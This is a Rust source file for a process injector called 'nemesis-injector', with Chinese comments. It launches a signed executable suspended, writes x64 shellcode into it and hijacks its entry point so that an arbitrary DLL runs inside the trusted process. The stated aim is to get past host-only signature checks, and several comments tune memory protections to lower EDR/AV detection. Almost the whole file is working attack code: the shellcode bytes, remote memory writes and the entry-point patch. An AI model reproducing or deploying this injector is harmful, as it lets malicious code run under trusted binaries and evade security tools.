//! nemesis-injector —— 挂起启动 + EP 注入（同步接管版）
//!
//! 用途：在已签名进程（如 SbieCtrl.exe）的上下文里跑自己的 DLL，
//! 绕过"主映像签名校验"类检查（校验只验宿主 exe，不验注入的 DLL）。
//!
//! 流程（移植自 C:\Lenovo\launcher.c）：
//! CREATE_SUSPENDED → 读 PEB.ImageBase + PE OEP → 远程分配 RWX → 写 shellcode
//! → 把 OEP 首 12 字节改成 `mov rax,shellcode;jmp rax` → ResumeThread。
//! 主线程到 EP 跳进 shellcode：LoadLibraryA(dll) → GetProcAddress("Run") → call Run()。
//! DLL 的 Run() 内部 ExitProcess 收尾，宿主原流程不执行。
//!
//! 仅 Windows（x64）。非 Windows 编译为 stub 保 cargo check 绿。

#![cfg(windows)]

pub mod ziwei_attach;
pub mod ziwei_wow64;

use windows_sys::Win32::Foundation::{CloseHandle, HANDLE};
use windows_sys::Win32::System::Diagnostics::Debug::WriteProcessMemory;
use windows_sys::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress};
use windows_sys::Win32::System::Memory::{
    MEM_COMMIT, MEM_RELEASE, MEM_RESERVE, PAGE_EXECUTE_READ, PAGE_EXECUTE_READWRITE,
    PAGE_PROTECTION_FLAGS, VirtualAllocEx, VirtualFreeEx, VirtualProtectEx,
};
use windows_sys::Win32::System::Threading::{
    CreateProcessA, IsWow64Process, PROCESS_INFORMATION, ResumeThread, STARTUPINFOA,
};

use thiserror::Error;

const CREATE_SUSPENDED: u32 = 0x00000004;
const PEB_IMAGEBASE_OFFSET: usize = 0x10;

#[derive(Error, Debug)]
pub enum InjectError {
    #[error("CreateProcess 失败: {0}")]
    CreateProcess(u32),
    #[error("NtQueryInformationProcess 失败")]
    QueryInfo,
    #[error("读 PEB.ImageBase 失败")]
    ReadPeb,
    #[error("读 PE 头失败")]
    ReadPe,
    #[error("目标进程是 WOW64(x86)，本注入器仅支持 x64")]
    Wow64,
    #[error(
        "IsWow64Process 查询失败: {0}——目标位数未知，拒绝注入（fail-closed：x64 shellcode 写进 32 位宿主的 EP = 执行野机器码必崩）"
    )]
    Wow64Query(u32),
    #[error("解析 kernel32 API 失败")]
    ResolveApi,
    #[error("VirtualAllocEx 失败: {0}")]
    Alloc(u32),
    #[error("WriteProcessMemory(shellcode) 失败: {0}")]
    WriteShell(u32),
    #[error("VirtualProtectEx(EP) 失败: {0}")]
    ProtectEp(u32),
    #[error("WriteProcessMemory(EP) 失败: {0}")]
    WriteEp(u32),
    #[error(
        "注入 DLL 路径超长（{0} 字节，上限 255——超出会覆写 shellcode \"Run\\0\" 名字区致宿主死循环）"
    )]
    DllPathTooLong(usize),
    #[error(
        "注入 DLL 路径为空——LoadLibraryA(\"\") 在目标内必失败，shellcode jmp self 死循环（宿主 100% CPU 永久空转），必须在 spawn 前诚实拒绝"
    )]
    DllPathEmpty,
    #[error(
        "注入 DLL 路径含非 ASCII 字符（LoadLibraryA 按 ANSI 代码页解读 UTF-8 字节必失败——请用纯 ASCII 路径）"
    )]
    DllPathNotAscii,
}

// ---------------------------------------------------------------------------
// x64 shellcode（与 launcher.c 完全一致）。运行时补 8 个绝对地址。
// 对齐：and rsp,-16; sub rsp,0x20 保证 call 时 RSP ≡ 0 mod 16。
// ---------------------------------------------------------------------------
const OFF_DLLPATH: usize = 0x0A;
const OFF_LOADLIB: usize = 0x14;
const OFF_NAME: usize = 0x23;
const OFF_GPA: usize = 0x2D;
const SHCODE_SIZE: usize = 0x40;
const OFF_DATA_DLLPATH: usize = 0x100;
const OFF_DATA_NAME: usize = 0x200;

const SHELLCODE: [u8; SHCODE_SIZE] = [
    0x48, 0x83, 0xE4, 0xF0, /* 00 and rsp,-16      */
    0x48, 0x83, 0xEC, 0x20, /* 04 sub rsp,0x20     */
    0x48, 0xB9, 0, 0, 0, 0, 0, 0, 0, 0, /* 08 mov rcx, dllpath */
    0x48, 0xB8, 0, 0, 0, 0, 0, 0, 0, 0, /* 12 mov rax, LoadLib */
    0xFF, 0xD0, /* 1C call rax         */
    0x48, 0x89, 0xC1, /* 1E mov rcx, rax     */
    0x48, 0xBA, 0, 0, 0, 0, 0, 0, 0, 0, /* 21 mov rdx, "Run"   */
    0x48, 0xB8, 0, 0, 0, 0, 0, 0, 0, 0, /* 2B mov rax, GPA     */
    0xFF, 0xD0, /* 35 call rax         */
    0x48, 0x85, 0xC0, /* 37 test rax,rax     */
    0x74, 0x02, /* 3A jz +2 -> 0x3E    */
    0xFF, 0xD0, /* 3C call rax (Run)   */
    0xEB, 0xFE, /* 3E jmp self (spin)  */
];

#[repr(C)]
#[derive(Default, Clone, Copy)]
struct ProcessBasicInfo {
    exit_status: usize,
    peb_base_address: usize,
    affinity_mask: usize,
    base_priority: usize,
    unique_process_id: usize,
    reserved3: usize,
}

unsafe extern "system" {
    fn NtQueryInformationProcess(
        process_handle: HANDLE,
        info_class: u32,
        info: *mut std::ffi::c_void,
        info_len: u32,
        ret_len: *mut u32,
    ) -> i32;
    fn ReadProcessMemory(
        h_process: HANDLE,
        lp_base_address: *const std::ffi::c_void,
        lp_buffer: *mut std::ffi::c_void,
        n_size: usize,
        lp_number_of_bytes_read: *mut usize,
    ) -> i32;
}

fn put64(p: &mut [u8], off: usize, v: u64) {
    p[off..off + 8].copy_from_slice(&v.to_le_bytes());
}

/// 注入 DLL 路径装配校验（统一定义：launch 预检与 shellcode 装配同源）。
///
/// - **ASCII**：shellcode 走 `LoadLibraryA`（ANSI 语义）——非 ASCII 的 UTF-8
///   字节序列按本机代码页解读必变成别的路径 → 目标内加载失败 → shellcode
///   `jmp self` 死循环（宿主 100% CPU 永久空转），必须在 spawn 前诚实拒绝。
/// - **长度**：路径数据窗容量 = `OFF_DATA_NAME - OFF_DATA_DLLPATH - 1`（255，
///   留 NUL）——超限的旧实现按 `min` 静默截断，且尾字节/NUL 会覆写
///   OFF_DATA_NAME 的 "Run\0" 名字区 → 目标内 GetProcAddress 失败 → 同型
///   `jmp self` 死循环。红线。
fn validate_dll_path(dll_path: &str) -> Result<(), InjectError> {
    const DLLPATH_MAX: usize = OFF_DATA_NAME - OFF_DATA_DLLPATH - 1; // 255
    let bytes = dll_path.as_bytes();
    // BUG-20261213-036：空路径与超长/非 ASCII 同一死亡模式（LoadLibraryA("")
    // 目标内必败 → jmp self 死循环），同走 spawn 前诚实拒绝，不得带病启动宿主。
    if bytes.is_empty() {
        return Err(InjectError::DllPathEmpty);
    }
    if bytes.len() > DLLPATH_MAX {
        return Err(InjectError::DllPathTooLong(bytes.len()));
    }
    if !bytes.is_ascii() {
        return Err(InjectError::DllPathNotAscii);
    }
    Ok(())
}

/// 读远程进程 PEB 的 `ImageBaseAddress`（初始映像 = 主模块 exe 基址，x64 PEB
/// +0x10）。
///
/// 内核创建进程时写入、不依赖用户态 loader——进程启动窗口内（ToolHelp 模块
/// 快照可能只有一条 ntdll.dll 的状态）该值已有效。WOW64(x86) 目标下 PEB64
/// 的该字段同样指 32 位 exe 基址（内核写初始映像基址不分位数）。
///
/// 注入路径（OEP 定位）与 ziwei 目标选择路径（主模块身份核对）共用本实现
/// （单一真相源）。
///
/// # Safety
///
/// `hp` 必须是以 `PROCESS_QUERY_LIMITED_INFORMATION | PROCESS_VM_READ` 权限
/// 打开的合法进程句柄——本函数对其解引用读远程内存。
pub unsafe fn remote_image_base(hp: HANDLE) -> Result<u64, InjectError> {
    unsafe {
        let mut pbi = ProcessBasicInfo::default();
        let mut ret: u32 = 0;
        if NtQueryInformationProcess(
            hp,
            0, // ProcessBasicInformation
            &mut pbi as *mut _ as *mut _,
            std::mem::size_of::<ProcessBasicInfo>() as u32,
            &mut ret,
        ) < 0
            || pbi.peb_base_address == 0
        {
            return Err(InjectError::QueryInfo);
        }
        let mut image_base: u64 = 0;
        let mut done: usize = 0;
        let peb_ib = (pbi.peb_base_address + PEB_IMAGEBASE_OFFSET) as *const _;
        if ReadProcessMemory(
            hp,
            peb_ib,
            &mut image_base as *mut _ as *mut _,
            8,
            &mut done,
        ) == 0
            || image_base == 0
        {
            return Err(InjectError::ReadPeb);
        }
        Ok(image_base)
    }
}

/// 读远程进程的 OEP（ImageBase + PE AddressOfEntryPoint）。
fn get_remote_oep(hp: HANDLE) -> Result<u64, InjectError> {
    let image_base = unsafe { remote_image_base(hp) }?;
    unsafe {
        let mut done: usize = 0;
        let mut hdr = [0u8; 0x40];
        if ReadProcessMemory(
            hp,
            image_base as *const _,
            hdr.as_mut_ptr() as *mut _,
            0x40,
            &mut done,
        ) == 0
        {
            return Err(InjectError::ReadPe);
        }
        let e_lfanew = u32::from_le_bytes(hdr[0x3C..0x40].try_into().unwrap()) as u64;
        let mut nt = [0u8; 0x40];
        if ReadProcessMemory(
            hp,
            (image_base + e_lfanew) as *const _,
            nt.as_mut_ptr() as *mut _,
            0x40,
            &mut done,
        ) == 0
        {
            return Err(InjectError::ReadPe);
        }
        // NT 头: 4 sig + 0x14 FileHeader → OptionalHeader；AddressOfEntryPoint 在 OptionalHeader +0x10
        let aoep = u32::from_le_bytes(nt[0x18 + 0x10..0x18 + 0x14].try_into().unwrap()) as u64;
        Ok(image_base + aoep)
    }
}

/// 收集当前进程环境为 `KEY=VALUE` 字符串形态（ANSI 环境块装配单一来源，
/// 纯函数可单测）。
///
/// 必须走 `vars_os` + `to_string_lossy`，禁回退 `std::env::vars()`：后者在
/// 任一环境变量名/值非 valid Unicode 时当场 panic（Windows 环境块允许非配
/// 对代理项码元），而本块的编码意图恰是 lossy 降级（非 ASCII → '?'，见
/// `launch_and_inject_with_env` 内的转换循环）——收集步不得抢先把「容忍
/// 降级」升级成进程崩溃（BUG-20261125-014）。
fn collect_env_pairs() -> Vec<String> {
    std::env::vars_os()
        .map(|(k, v)| format!("{}={}", k.to_string_lossy(), v.to_string_lossy()))
        .collect()
}

/// 挂起启动 + EP 注入。
///
/// - `target_exe`：宿主 exe 全路径（已签名的目标，如 SbieCtrl.exe）
/// - `dll_path`：要注入的 DLL 全路径（DLL 需导出 `Run` —— extern "C" 无参无返回）
/// - `creation_flags_extra`：额外 CreateProcess 标志（默认加 CREATE_NO_WINDOW，避免弹窗）
///
/// 返回进程句柄 + 主线程句柄。调用方负责 wait / close。
pub fn launch_and_inject(
    target_exe: &str,
    dll_path: &str,
    creation_flags_extra: u32,
) -> Result<(HANDLE, HANDLE), InjectError> {
    launch_and_inject_with_env(target_exe, dll_path, creation_flags_extra, &[])
}

/// 同 [`launch_and_inject`]，并给宿主进程注入额外环境变量
/// （注入的 DLL 经 GetEnvironmentVariable 读取配置）。
pub fn launch_and_inject_with_env(
    target_exe: &str,
    dll_path: &str,
    creation_flags_extra: u32,
    env: &[(&str, &str)],
) -> Result<(HANDLE, HANDLE), InjectError> {
    // fail-fast：路径不合法时不要 spawn 宿主进程（旧实现会带病启动后注入
    // 失败 → 宿主空转死循环；校验与 shellcode 装配同源见 validate_dll_path）。
    validate_dll_path(dll_path)?;
    unsafe {
        // CREATE_SUSPENDED + 调用方额外标志（CREATE_NO_WINDOW=0x08000000 默认加，防弹窗）
        let flags = CREATE_SUSPENDED | creation_flags_extra | 0x08000000;
        let mut si: STARTUPINFOA = std::mem::zeroed();
        si.cb = std::mem::size_of::<STARTUPINFOA>() as u32;
        let mut pi: PROCESS_INFORMATION = std::mem::zeroed();

        // 命令行（ANSI，带引号）
        let mut cmd: Vec<u8> = Vec::new();
        cmd.push(b'"');
        cmd.extend_from_slice(target_exe.as_bytes());
        cmd.push(b'"');
        cmd.push(0);

        // Build the ANSI environment block: inherit the parent env (lossily
        // encoded to the ANSI code page — all eval paths are ASCII), then
        // apply the caller's overrides. The injected DLL reads env via
        // GetEnvironmentVariableA, which matches this encoding exactly.
        let mut vars: Vec<String> = collect_env_pairs();
        for (k, v) in env {
            let needle = format!("{k}=");
            vars.retain(|s| !s.starts_with(&needle));
            vars.push(format!("{k}={v}"));
        }
        vars.sort();
        let mut env_block: Vec<u8> = Vec::new();
        for s in &vars {
            // Lossy ANSI encode: non-ASCII chars become '?' rather than
            // corrupting the block with raw UTF-8 bytes.
            for b in s.chars().map(|c| if c.is_ascii() { c as u8 } else { b'?' }) {
                env_block.push(b);
            }
            env_block.push(0);
        }
        env_block.push(0); // terminating double-NUL

        if CreateProcessA(
            std::ptr::null(),
            cmd.as_mut_ptr(),
            std::ptr::null(),
            std::ptr::null(),
            0,
            flags,
            env_block.as_ptr() as *const _,
            std::ptr::null(),
            &si,
            &mut pi,
        ) == 0
        {
            return Err(InjectError::CreateProcess(
                std::io::Error::last_os_error().raw_os_error().unwrap_or(0) as u32,
            ));
        }

        let hp = pi.hProcess;
        let ht = pi.hThread;

        // WOW64 检查（仅 x64）——查询失败也诚实拒绝（fail-closed）：位数
        // 未知时继续注入 = 32 位宿主被 x64 shellcode 写 EP 必崩。与
        // validate_dll_path 的 spawn 前 fail-fast 同一纪律（BUG-20261129-035）。
        // 失败臂必须 Resume 宿主再收句柄（abandon_suspended_process）——
        // 旧实现只 CloseHandle：进程仍 CREATE_SUSPENDED，句柄一关再无人
        // 持有能唤醒它的引用，永久挂起 = 僵尸进程泄漏，绕过了下方注入
        // 失败臂「至少不留挂起进程」的同一纪律。BUG-20261201-114。
        if let Err(e) = check_target_arch(hp) {
            abandon_suspended_process(ht, hp);
            return Err(e);
        }

        let result = inject_ep_hijack(hp, dll_path);

        // 无论注入成败都 Resume（注入失败则宿主正常跑，至少不留挂起进程）
        if ResumeThread(ht) == u32::MAX {
            tracing::warn!("ResumeThread 失败，进程可能仍挂起");
        }

        match result {
            Ok(()) => Ok((hp, ht)),
            Err(e) => {
                CloseHandle(ht);
                CloseHandle(hp);
                Err(e)
            }
        }
    }
}

/// 目标位数检查（launch 预检单一入口，独立成函数供回归锁直测）。
///
/// - 查询失败 → `Wow64Query`（fail-closed，位数未知不注入）；
/// - WOW64(x86) → `Wow64`（本注入器仅支持 x64）；
/// - x64 → Ok。
fn check_target_arch(hp: HANDLE) -> Result<(), InjectError> {
    let mut wow64: i32 = 0;
    if unsafe { IsWow64Process(hp, &mut wow64) } == 0 {
        return Err(InjectError::Wow64Query(
            std::io::Error::last_os_error().raw_os_error().unwrap_or(0) as u32,
        ));
    }
    if wow64 != 0 {
        return Err(InjectError::Wow64);
    }
    Ok(())
}

/// 放弃一个仍挂起的注入目标：Resume 主线程后关闭双句柄。
///
/// 调用点 = launch 流程在 CreateProcess 成功后、注入开始前的预检失败臂
///（arch 预检）。此刻宿主还 CREATE_SUSPENDED，且 EP/远程页都尚未动过——
/// Resume 后宿主就是原样运行自己的 main，跑完自然退出。若只 CloseHandle
/// 不 Resume，句柄一关再无人持有能唤醒它的引用，进程永久挂起 = 僵尸
/// 泄漏（BUG-20261201-114）。Resume 尽力语义：失败仅 warn（句柄仍要关，
/// 不掩盖主错误），与下方注入失败臂的「至少不留挂起进程」纪律同源。
fn abandon_suspended_process(ht: HANDLE, hp: HANDLE) {
    unsafe {
        if ResumeThread(ht) == u32::MAX {
            tracing::warn!("abandon: ResumeThread 失败，进程可能仍挂起");
        }
        CloseHandle(ht);
        CloseHandle(hp);
    }
}

/// 恢复 EP 页原保护（单一真相源，成功/失败两路共用；独立成函数供
/// 回归锁 own-process 直测）。
///
/// EP 的 12 字节劫持跳转写完后，宿主原入口代码不再被执行（主线程到 EP
/// 即跳进 shellcode）——页保护残留 PAGE_EXECUTE_READWRITE 没有任何功能
/// 价值，却是最典型的 EDR/AV 扫描特征面（失败路径注释同源结论）。尽力
/// 语义：恢复失败返回 false 由调用方记 warn，不掩盖主结果。
/// BUG-20261201-115。
fn restore_ep_protection(hp: HANDLE, oep: u64, old_prot: PAGE_PROTECTION_FLAGS) -> bool {
    let mut tmp: PAGE_PROTECTION_FLAGS = 0;
    unsafe { VirtualProtectEx(hp, oep as *const _, 16, old_prot, &mut tmp) != 0 }
}

/// 收紧远程注入页保护 RWX → PAGE_EXECUTE_READ（EP 劫持 shellcode 页与
/// ziwei attach 参数/stub 页两路共用的单一真相源）。
///
/// 页内容经 WriteProcessMemory 写入完成后，W 位不再有任何功能价值：
/// shellcode/stub 无自修改（数据区 0x100/0x200、参数块只读），执行只需
/// E 位；后续若需跨进程再写，WriteProcessMemory 自带临时保护调整，与页
/// 常驻保护无关。RWX 私有提交是最典型的 EDR/AV 扫描特征面——与
/// BUG-20261201-115 EP 页恢复同一纪律（该修复的横向排查曾把注入页以
/// 「需要执行」为由排除，理由混淆 E 与 W：RX 同样可执行，BUG-20261211-030
/// 推翻补齐）。
///
/// 尽力语义：失败返回 false 由调用方记 warn，不掩盖主结果（RWX 页功能
/// 上仍正确，收紧失败只影响特征面）。
fn tighten_remote_page_rx(hp: HANDLE, base: u64, size: usize) -> bool {
    let mut old_prot: PAGE_PROTECTION_FLAGS = 0;
    unsafe { VirtualProtectEx(hp, base as *const _, size, PAGE_EXECUTE_READ, &mut old_prot) != 0 }
}

fn inject_ep_hijack(hp: HANDLE, dll_path: &str) -> Result<(), InjectError> {
    unsafe {
        let oep = get_remote_oep(hp)?;
        tracing::info!("OEP = 0x{:X}", oep);

        let base = VirtualAllocEx(
            hp,
            std::ptr::null(),
            0x1000,
            MEM_COMMIT | MEM_RESERVE,
            PAGE_EXECUTE_READWRITE,
        );
        if base.is_null() {
            return Err(InjectError::Alloc(
                std::io::Error::last_os_error().raw_os_error().unwrap_or(0) as u32,
            ));
        }
        let base_addr = base as u64;
        tracing::info!("remote block = 0x{:X}", base_addr);

        // 远程页已落定：此后任何失败路径统一回收（对照同 crate
        // ziwei_attach::attach_with_handle 的全路径 VirtualFreeEx 纪律——
        // 旧实现注入失败时 0x1000 RWX 孤儿页留在宿主进程直到退出，
        // 而宿主 Resume 后还要正常运行。BUG-20261129-035）。
        let install = || -> Result<(), InjectError> {
            let k32 = GetModuleHandleA(c"kernel32.dll".as_ptr().cast());
            if k32.is_null() {
                return Err(InjectError::ResolveApi);
            }
            let load_lib_addr = GetProcAddress(k32, c"LoadLibraryA".as_ptr().cast())
                .ok_or(InjectError::ResolveApi)? as usize as u64;
            let gpa_addr = GetProcAddress(k32, c"GetProcAddress".as_ptr().cast())
                .ok_or(InjectError::ResolveApi)? as usize as u64;

            let sc = build_shellcode_image(dll_path, base_addr, load_lib_addr, gpa_addr)?;

            let mut done: usize = 0;
            if WriteProcessMemory(hp, base, sc.as_ptr().cast(), 0x1000, &mut done) == 0 {
                return Err(InjectError::WriteShell(
                    std::io::Error::last_os_error().raw_os_error().unwrap_or(0) as u32,
                ));
            }
            // BUG-20261211-030：页内容写完即收紧 RWX→RX（W 位再无功能价值
            // ——shellcode 无自修改、数据区只读；执行只需 E，RX 同样可执行）。
            // BUG-20261201-115 的横向排查曾以「shellcode 需要执行」为由排除
            // 本页——理由混淆 E 与 W，RWX 残留与 EP 页同性质（EDR/AV 特征面）。
            // 尽力语义：收紧失败仅 warn，不影响注入功能（RWX 功能上仍正确）。
            if !tighten_remote_page_rx(hp, base_addr, 0x1000) {
                tracing::warn!("注入页 RWX→RX 收紧失败，页残留可写（特征面）");
            }

            // EP 首 12 字节改成 mov rax,base; jmp rax
            let mut old_prot: PAGE_PROTECTION_FLAGS = 0;
            if VirtualProtectEx(
                hp,
                oep as *const _,
                16,
                PAGE_EXECUTE_READWRITE,
                &mut old_prot,
            ) == 0
            {
                return Err(InjectError::ProtectEp(
                    std::io::Error::last_os_error().raw_os_error().unwrap_or(0) as u32,
                ));
            }
            let mut jmp = [0u8; 12];
            jmp[0] = 0x48;
            jmp[1] = 0xB8;
            jmp[2..10].copy_from_slice(&base_addr.to_le_bytes());
            jmp[10] = 0xFF;
            jmp[11] = 0xE0;
            if WriteProcessMemory(
                hp,
                oep as *const _,
                jmp.as_mut_ptr() as *mut _,
                12,
                &mut done,
            ) == 0
            {
                // EP 页此时已是 RWX：宿主 Resume 后还要正常运行，尽力
                // 恢复原保护再报错（恢复自身失败不掩盖主错误——EP 权限
                // 残留 RWX 是 EDR/AV 特征面）。BUG-20261129-035。
                if !restore_ep_protection(hp, oep, old_prot) {
                    tracing::warn!("EP 原保护恢复失败（WriteEp 失败路径），页残留 RWX");
                }
                return Err(InjectError::WriteEp(
                    std::io::Error::last_os_error().raw_os_error().unwrap_or(0) as u32,
                ));
            }
            // 成功路径同样恢复：宿主主线程到 EP 只执行 12 字节劫持跳转
            // （此刻尚未 Resume，写入已同步完成），原入口代码不再被
            // 执行——RWX 残留同样没有功能价值、只有特征面。旧实现只在
            // 失败路径恢复 = 同一特征面在成功路径永久残留。尽力语义：
            // 恢复失败仅 warn，不掩盖注入成功。BUG-20261201-115。
            if !restore_ep_protection(hp, oep, old_prot) {
                tracing::warn!("EP 原保护恢复失败（注入成功路径），页残留 RWX");
            }
            Ok(())
        };
        let result = install();
        if result.is_err() {
            VirtualFreeEx(hp, base, 0, MEM_RELEASE);
        } else {
            // FlushInstructionCache 非必需（WriteProcessMemory 已同步缓存），省略。
            tracing::info!(
                "EP hijack installed: LoadLibrary -> GetProcAddress(\"Run\") -> call Run"
            );
        }
        result
    }
}

/// 组装完整 shellcode 镜像（0x1000 字节）：shellcode + 立即数补丁 + 数据区
/// （dllpath @0x100 / "Run\0" @0x200）。纯函数——布局与失败面由 tests 钉死。
fn build_shellcode_image(
    dll_path: &str,
    remote_base: u64,
    load_lib: u64,
    gpa: u64,
) -> Result<[u8; 0x1000], InjectError> {
    validate_dll_path(dll_path)?;
    let mut sc = [0u8; 0x1000];
    sc[..SHCODE_SIZE].copy_from_slice(&SHELLCODE);
    put64(&mut sc, OFF_DLLPATH, remote_base + OFF_DATA_DLLPATH as u64);
    put64(&mut sc, OFF_LOADLIB, load_lib);
    put64(&mut sc, OFF_NAME, remote_base + OFF_DATA_NAME as u64);
    put64(&mut sc, OFF_GPA, gpa);

    // dllpath 写到 OFF_DATA_DLLPATH（validate 已保证 ≤255 + ASCII，不会
    // 触及 OFF_DATA_NAME 名字区）
    let dp = &mut sc[OFF_DATA_DLLPATH..];
    let bytes = dll_path.as_bytes();
    dp[..bytes.len()].copy_from_slice(bytes);
    dp[bytes.len()] = 0;
    // "Run\0" 写到 OFF_DATA_NAME
    sc[OFF_DATA_NAME..OFF_DATA_NAME + 4].copy_from_slice(b"Run\0");
    Ok(sc)
}

// 抑制未使用 import 说明：LoadLibraryA/GetProcAddress 在 shellcode 里间接调用，
// 注入器自身只取它们的地址（GetModuleHandleA + GetProcAddress），不直接 import。

/// 关闭句柄对（便利函数）。
///
/// # Safety
/// `hp` / `ht` 必须是本注入器（[`launch_and_inject`] 系列）返回的**有效**
/// 句柄，且每个句柄只调用一次——传入野指针或重复关闭是未定义行为
///（Windows 句柄值可能被复用，误关会影响无关对象）。标 `unsafe` 是
/// 语义修正（安全签名接裸 HANDLE 属于把 UB 包进 safe API），非应付 lint。
pub unsafe fn close_handles(hp: HANDLE, ht: HANDLE) {
    unsafe {
        CloseHandle(ht);
        CloseHandle(hp);
    }
}

/// 等待进程退出（阻塞），返回退出码。
///
/// # Safety
/// `hp` 必须是本注入器返回的**有效**进程句柄；句柄被并发关闭或已释放
/// 后调用是未定义行为。
pub unsafe fn wait_and_get_exit(hp: HANDLE) -> Option<u32> {
    use windows_sys::Win32::System::Threading::{
        GetExitCodeProcess, INFINITE, WaitForSingleObject,
    };
    unsafe {
        if WaitForSingleObject(hp, INFINITE) != 0 {
            return None;
        }
        let mut code: u32 = 0;
        if GetExitCodeProcess(hp, &mut code) == 0 {
            return None;
        }
        Some(code)
    }
}

#[cfg(test)]
mod tests;
